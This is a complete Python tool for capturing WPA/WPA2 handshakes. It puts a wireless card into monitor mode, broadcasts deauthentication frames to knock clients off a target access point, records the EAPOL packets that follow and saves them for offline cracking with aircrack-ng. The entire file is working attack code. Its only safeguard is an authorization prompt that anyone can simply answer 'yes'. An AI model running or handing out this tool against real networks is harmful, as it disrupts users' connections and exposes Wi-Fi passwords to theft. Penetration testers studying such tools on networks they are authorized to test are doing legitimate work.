#!/usr/bin/env python3
"""
WPA/WPA2 Handshake Capture Tool
Captures 4-way handshake for authorized security testing
AUTHORIZED USE ONLY
"""

import os
import sys
import argparse
import time
from datetime import datetime
from scapy.all import *
from scapy.layers.dot11 import Dot11, Dot11Deauth, RadioTap, EAPOL
from colorama import Fore, Style, init

init(autoreset=True)


class HandshakeCapture:
    """Capture WPA/WPA2 handshakes for authorized testing"""
    
    def __init__(self, interface: str, bssid: str, channel: int):
        self.interface = interface
        self.bssid = bssid.upper()
        self.channel = channel
        self.handshake_packets = []
        self.eapol_count = 0
        self.capture_complete = False
    
    def check_authorization(self) -> bool:
        """Verify authorization"""
        print(f"\n{Fore.RED}{'='*70}")
        print(f"{Fore.RED}CRITICAL: HANDSHAKE CAPTURE AUTHORIZATION")
        print(f"{Fore.RED}{'='*70}")
        print(f"\n{Fore.YELLOW}You are about to capture WPA/WPA2 handshakes.")
        print(f"{Fore.YELLOW}This is an invasive security testing technique.")
        print(f"\n{Fore.WHITE}Target BSSID: {self.bssid}")
        print(f"{Fore.WHITE}Target Channel: {self.channel}")
        print(f"\n{Fore.WHITE}Do you have explicit written authorization for this network? (yes/no): ", end='')
        
        response = input().strip().lower()
        if response != 'yes':
            print(f"\n{Fore.RED}[!] Authorization not confirmed. Exiting.")
            return False
        
        print(f"\n{Fore.GREEN}[+] Authorization confirmed.")
        return True
    
    def enable_monitor_mode(self) -> bool:
        """Enable monitor mode"""
        try:
            print(f"{Fore.YELLOW}[*] Enabling monitor mode on {self.interface}...")
            os.system(f'ip link set {self.interface} down')
            os.system(f'iwconfig {self.interface} mode monitor')
            os.system(f'ip link set {self.interface} up')
            print(f"{Fore.GREEN}[+] Monitor mode enabled")
            return True
        except Exception as e:
            print(f"{Fore.RED}[!] Failed to enable monitor mode: {e}")
            return False
    
    def set_channel(self):
        """Set WiFi channel"""
        os.system(f'iwconfig {self.interface} channel {self.channel}')
        print(f"{Fore.GREEN}[+] Set to channel {self.channel}")
    
    def send_deauth(self, client_mac: str = None, count: int = 5):
        """Send deauthentication packets"""
        print(f"{Fore.YELLOW}[*] Sending deauthentication packets...")
        
        # If no specific client, broadcast deauth
        if client_mac is None:
            client_mac = "FF:FF:FF:FF:FF:FF"
        
        # Create deauth packet
        packet = RadioTap() / \
                 Dot11(addr1=client_mac, addr2=self.bssid, addr3=self.bssid) / \
                 Dot11Deauth(reason=7)
        
        # Send deauth packets
        for i in range(count):
            sendp(packet, iface=self.interface, verbose=0)
            time.sleep(0.1)
        
        print(f"{Fore.GREEN}[+] Sent {count} deauth packets")
    
    def packet_handler(self, packet):
        """Handle captured packets"""
        if packet.haslayer(EAPOL):
            # Check if packet is from our target BSSID
            if packet.haslayer(Dot11):
                addr2 = packet[Dot11].addr2
                addr1 = packet[Dot11].addr1
                
                if addr2 and addr1:
                    if self.bssid in [addr2.upper(), addr1.upper()]:
                        self.eapol_count += 1
                        self.handshake_packets.append(packet)
                        
                        print(f"{Fore.GREEN}[+] EAPOL packet captured! "
                              f"({self.eapol_count}/4)")
                        
                        # We need 4 EAPOL packets for a complete handshake
                        if self.eapol_count >= 4:
                            self.capture_complete = True
                            print(f"{Fore.GREEN}[✓] Handshake captured successfully!")
                            return True
        
        return False
    
    def capture_handshake(self, timeout: int = 300, deauth: bool = True):
        """Capture WPA/WPA2 handshake"""
        if not self.check_authorization():
            return False
        
        if os.geteuid() != 0:
            print(f"{Fore.RED}[!] This tool requires root privileges")
            sys.exit(1)
        
        if not self.enable_monitor_mode():
            return False
        
        self.set_channel()
        
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.CYAN}Handshake Capture")
        print(f"{Fore.CYAN}{'='*70}\n")
        print(f"{Fore.WHITE}Target BSSID: {self.bssid}")
        print(f"{Fore.WHITE}Channel: {self.channel}")
        print(f"{Fore.WHITE}Timeout: {timeout} seconds\n")
        
        # Send deauth if requested
        if deauth:
            self.send_deauth()
        
        print(f"{Fore.YELLOW}[*] Listening for handshake packets...")
        print(f"{Fore.YELLOW}[*] Press Ctrl+C to stop\n")
        
        start_time = time.time()
        
        try:
            # Start packet capture
            sniff(
                iface=self.interface,
                prn=self.packet_handler,
                timeout=timeout,
                stop_filter=lambda x: self.capture_complete
            )
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[*] Capture interrupted by user")
        
        elapsed = time.time() - start_time
        
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.WHITE}Capture Summary:")
        print(f"{Fore.WHITE}  EAPOL packets captured: {self.eapol_count}")
        print(f"{Fore.WHITE}  Time elapsed: {elapsed:.2f} seconds")
        
        if self.capture_complete:
            print(f"{Fore.GREEN}  Status: Handshake captured successfully!")
            self.save_handshake()
            return True
        else:
            print(f"{Fore.RED}  Status: Incomplete handshake")
            if self.eapol_count > 0:
                print(f"{Fore.YELLOW}[*] Partial handshake captured. You may retry.")
            return False
    
    def save_handshake(self):
        """Save captured handshake to file"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        bssid_clean = self.bssid.replace(':', '')
        filename = f"reports/handshake_{bssid_clean}_{timestamp}.cap"
        
        os.makedirs('reports', exist_ok=True)
        
        # Write packets to pcap file
        wrpcap(filename, self.handshake_packets)
        
        print(f"\n{Fore.GREEN}[+] Handshake saved to {filename}")
        print(f"{Fore.YELLOW}[*] You can now use tools like aircrack-ng to test password strength:")
        print(f"{Fore.WHITE}    aircrack-ng -w wordlist.txt {filename}")


def main():
    """Main execution function"""
    parser = argparse.ArgumentParser(
        description='WPA/WPA2 Handshake Capture - Authorized Testing Only'
    )
    parser.add_argument(
        '--interface', '-i',
        required=True,
        help='Wireless interface in monitor mode'
    )
    parser.add_argument(
        '--bssid', '-b',
        required=True,
        help='Target access point BSSID (MAC address)'
    )
    parser.add_argument(
        '--channel', '-c',
        type=int,
        required=True,
        help='WiFi channel of target network'
    )
    parser.add_argument(
        '--timeout', '-t',
        type=int,
        default=300,
        help='Capture timeout in seconds (default: 300)'
    )
    parser.add_argument(
        '--no-deauth',
        action='store_true',
        help='Do not send deauthentication packets (passive capture)'
    )
    
    args = parser.parse_args()
    
    capturer = HandshakeCapture(args.interface, args.bssid, args.channel)
    capturer.capture_handshake(args.timeout, not args.no_deauth)


if __name__ == '__main__':
    main()
